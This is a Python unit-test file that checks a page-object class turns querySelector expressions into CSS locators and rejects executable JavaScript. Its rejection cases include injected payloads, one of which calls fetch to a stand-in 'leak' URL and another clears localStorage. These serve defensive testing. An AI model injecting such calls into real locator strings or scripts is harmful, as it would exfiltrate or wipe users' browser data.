"""Unit tests for shared locator parsing."""

from __future__ import annotations

import pytest

from pages.base_page import BasePage, LocatorToken


class _NoEvaluatePage:
    def evaluate(self, *_args, **_kwargs):  # noqa: ANN002, ANN003
        raise AssertionError("js locator parsing must not evaluate arbitrary browser code")


@pytest.mark.parametrize(
    ("expression", "expected"),
    [
        ("document.querySelector('button[data-action=\"login\"]')", 'button[data-action="login"]'),
        ('document.querySelectorAll(".primary-action")', ".primary-action"),
    ],
)
def test_js_locator_accepts_query_selector_literals(expression: str, expected: str) -> None:
    page = BasePage(_NoEvaluatePage())  # type: ignore[arg-type]

    token = page._materialize_js_hook_if_needed(LocatorToken(strategy="js", value=expression))

    assert token == LocatorToken(strategy="css", value=expected)


@pytest.mark.parametrize(
    "expression",
    [
        "document.querySelector('button'); fetch('https://example.test/leak')",
        "(() => document.querySelector('button'))()",
        "window.localStorage.clear() || document.querySelector('button')",
    ],
)
def test_js_locator_rejects_executable_payloads(expression: str) -> None:
    page = BasePage(_NoEvaluatePage())  # type: ignore[arg-type]

    with pytest.raises(ValueError, match="JS locators only support document.querySelector"):
        page._materialize_js_hook_if_needed(LocatorToken(strategy="js", value=expression))
